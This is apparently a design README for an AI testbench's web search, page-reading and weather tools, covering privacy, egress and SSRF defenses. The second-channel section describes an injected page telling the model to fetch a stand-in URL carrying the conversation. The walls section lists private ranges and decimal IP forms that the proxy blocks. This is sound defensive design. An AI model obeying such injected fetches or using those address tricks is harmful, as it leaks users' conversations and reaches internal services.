# The web service

Three tools for the testbench's **Search** mode: `web_search`, which searches the open web, `read_page`, which reads one of the pages a search returned, and `weather`, which gets the National Weather Service's forecast for a ZIP code.  It is the only place in the testbench where the open web reaches a turn, and the classroom keeps its 11-28 ruling: classes get scholarly sources, and the open web stays here and in the Labs chamber.

| Tool | Takes | Returns |
|---|---|---|
| `web_search(intent, query)` | a few search words | up to 8 results, each with an id, its title, its address and a snippet |
| `read_page(intent, result, part)` | the id of a result | the page's text (a web page, plain text or a PDF), in parts of 16,000 characters |
| `weather(intent, zip, start, end)` | a US ZIP code and one date or two (or, with an OpenWeather key, `place` outside the US) | the NWS forecast for those days, by the hour for one or two days and by day and night for longer, with when it was issued, its address and any alerts |

## Two channels out, and the rule for each

**The search words** go to outside search engines.  That's the channel we chose, and the person is told so: the tool's description tells the model to leave out names and anything private, and the mode's privacy line says the same to the person.  The words go to the box's own SearXNG, which passes them on to the public engines from the box's address, with no name, no email and no cookie.

**The address a page is read from** is the second channel, and anything in a turn can write it.  A page the model has read can ask it to fetch `https://x.example/?d=<the conversation so far>`, and the fetch alone delivers the data, with no image rendered.  So `read_page` takes no address.  `web_search` gives each result an id (`[k7m2q9xd]`), and `read_page` takes the id and maps it back to the address the server handed out.  An address the model made up has no id, so it can't be read.  An id is 8 random characters, kept in memory for `WEB_RESULT_HOURS` (6) for the person whose search returned it, and for no one else.  (Vex's design, 2026-11-30.)

- **A typed address isn't read either.**  `read_page` refuses anything that looks like an address and says how to get it: search for the address itself, since a public page usually comes back as a result with an id, and if it doesn't, ask the person to paste the text.  LibreChat 0.8.8 has no way for the server to ask the person (no MCP elicitation), so this is the v1.  A gateway hook that takes addresses from the person's own messages could come later.
- **Ids are per person, not per conversation.**  0.8.8 can send `{{LIBRECHAT_BODY_CONVERSATIONID}}` in a header, but what it sends on a chat's first turn isn't measured yet, and a wrong value there would break every first-turn read.  A random id scoped to the person gives the same protection: a page in one chat can't name an id from another, because it never saw one.
- **A redirect needs no tracing.**  The site picks it, not the model.  Every hop is checked again (https, port 443, the proxy's address check), up to 5.

## The weather

On the bench, a weather question took 2 to 9 searches and still missed a forecast one pass in three, because weather pages are built by script and won't read.  `weather` is one call.  (Piper's proposal; xram's ruling on its shape, 2026-12-01.)

- **The model gives a ZIP code and dates, and nothing else.**  The ZIP must be exactly five digits and the dates `YYYY-MM-DD`, at most 14 days.  Anything else is refused before anything is sent.
- **The ZIP never leaves the box.**  `zcta.tsv.gz` is the Census Bureau's ZCTA gazetteer (public domain, 33,791 areas, 300 KB; `zcta_build.py` remakes it from the Census file).  The ZIP becomes its area's internal point, to 4 decimals, and only that point goes to `api.weather.gov`.  A ZIP with no area of its own (PO boxes only, one building, a new one) isn't in the table, and the tool says to ask for the ZIP of where they'll be.
- **One host.**  The server builds every address, and an address the NWS hands back (its forecast URLs) is followed only if it is on `api.weather.gov`.  The NWS's text (forecasts, alert headlines and instructions) goes through the same cleaning as a page.
- **The days pick the shape.**  One or two days come by the hour (sky, temperature, chance of precipitation, wind), for the umbrella question.  Longer comes by day and night periods with wind speed and direction and the NWS's own wording, for the which-day-is-best question.  Two days past the hourly forecast's end (about 6 days) come by day and night.  Hours already gone are left out.  Alerts for the point come either way.
- **Never a guess.**  Days past the forecast's end (about 7) get "there's no forecast for these days yet" and the day it runs to.  Days already past get "forecasts, not past weather".  Outside the US and its territories the NWS has no grid, and the tool tells the model to search.
- **Outside the US, only with a key.**  With `WEB_OPENWEATHER_KEY` set (`TESTBENCH_OPENWEATHER_KEY`, an OpenWeather key on the free plan), `weather` also takes `place` instead of `zip`: a town or city and its country's two-letter code (`Lyon, FR`).  The place is held to letters, spaces and `,.'-`, at most 80 characters, no digits (Vex's rule), and refused before anything is sent otherwise.  The name before the first comma goes to OpenWeather's geocoder, and the town's coordinates to its 5-day forecast in 3-hour steps.  One or two days come by the step, longer by the day.  A place the geocoder puts in the US is sent back to its ZIP code.  Every answer carries "Weather data © OpenWeather", which its terms want visible.  Its free plan permits commercial use (ODbL), 60 calls a minute; **One Call 3.0 is not the free plan** (it bills past 1,000 calls a day), so the key must be a free-plan one.  The key rides in OpenWeather's query string, so no answer or error quotes an OpenWeather address.  Without a key, the `place` argument doesn't exist and no place name goes anywhere; the tool says to search.  Open-Meteo is out: its free API is for evaluation only (xram, 12-01).
- **Kept:** grid points and places a day, forecasts ten minutes, in memory, keyed by place, never by person.

## The walls

- **No route out of its own.**  The service is on `testbench-web`, an internal network.  It reaches two things: the search engine, directly, and the open web only through `testbench-web-egress`.  The weather tool's calls to the NWS go through the proxy too.
- **The proxy holds the SSRF wall** (`egress.py`, the platform's sources proxy with `EGRESS_ALLOW=*`).  It opens `CONNECT <host>:443` and nothing else.  It resolves the name itself, refuses it if any address isn't public (`ipaddress.is_global`: 10/8, 172.16/12, 192.168/16, 100.64/10, 169.254/16, loopback, `0.0.0.0`, IPv4-mapped IPv6, ULA), and connects to the address it checked, so DNS rebinding can't slip between the check and the connection.  The compose network's names resolve to private addresses, so `litellm`, `openbao` and `testbench-mongo` are refused by name as well; the tests check each.  Decimal and octal forms (`2852039166`) resolve to what they mean and are refused.
- **What goes out:** https only (an http result is read as https, the same page), port 443 only, no name or password in an address, and never a cookie, a Referer or credentials.  The User-Agent names the service and `WEB_CONTACT` (the box's `SOURCES_CONTACT` by default).
- **What comes back:** text, HTML and PDF only, up to 3 MB of page or 10 MB of PDF (150 pages), as plain text.  Scripts, styles, navigation, forms and hidden elements are dropped, and a page's `main` or `article` is its text when it marks one.  The markdown that would make the chat fetch something (`![`) or carry something (`](`) is broken up, so page text the model copies can't draw a picture or make a live link.  The edge's `img-src` wall (`no_remote_images`) is the other half of that, and it must be on first.
- **Sized for LibreChat's middle cut.**  LibreChat cuts a tool result over 1.2 characters per context token out of its middle, so a page comes in parts of 16,000 characters, each under the cut for any context of 20,000 tokens or more, and the answer says which part is next.
- **Nothing kept that names anyone.**  Ids and the last 64 pages (for ten minutes, so part 2 isn't a second fetch) live in memory and go with a restart.  Nothing is written to disk.  The service logs no search, page or person.  The proxy logs each tunnel's host and size, never a path or a query, and it doesn't know who asked.  SearXNG logs a search only at debug, which its settings leave off.  The ids themselves are a record of what a named person searched for, held for 6 hours in memory, and the privacy line should say so.

## The search engine

SearXNG reads each engine's results page the way a browser would, so **which engines answer depends on the box's address.**  From a homelab address on 2026-11-30, Bing answered, DuckDuckGo and Startpage asked for a CAPTCHA, Brave rate-limited, and Google and Mojeek returned nothing.  The settings keep Bing on and the others in reserve.  When every engine refuses, `web_search` names them, and `/health` gives the last search's result count and the engines that didn't answer.  A box at work may get a different set.

**The backend is a seam** (`WEB_BACKEND`).  Only `searxng` exists today.  Foundry's Grounding with Bing doesn't return results: the model inside a Foundry agent writes an answer with URL citations, and Microsoft's terms require an interface to show the cited addresses and the Bing query address.  It goes behind the seam only once someone has decided that the chat showing what the model chose to cite meets that.

## Running it

- Profile `testbench-web` (the service, its proxy, and SearXNG), and `TESTBENCH_SEARCH_MODEL` for the mode.  `env.snippet` has the lines.
- One replica: the ids live in its memory, so a second copy would refuse the first one's ids.
- Tests, with no network: `python -m pytest web/tests`.
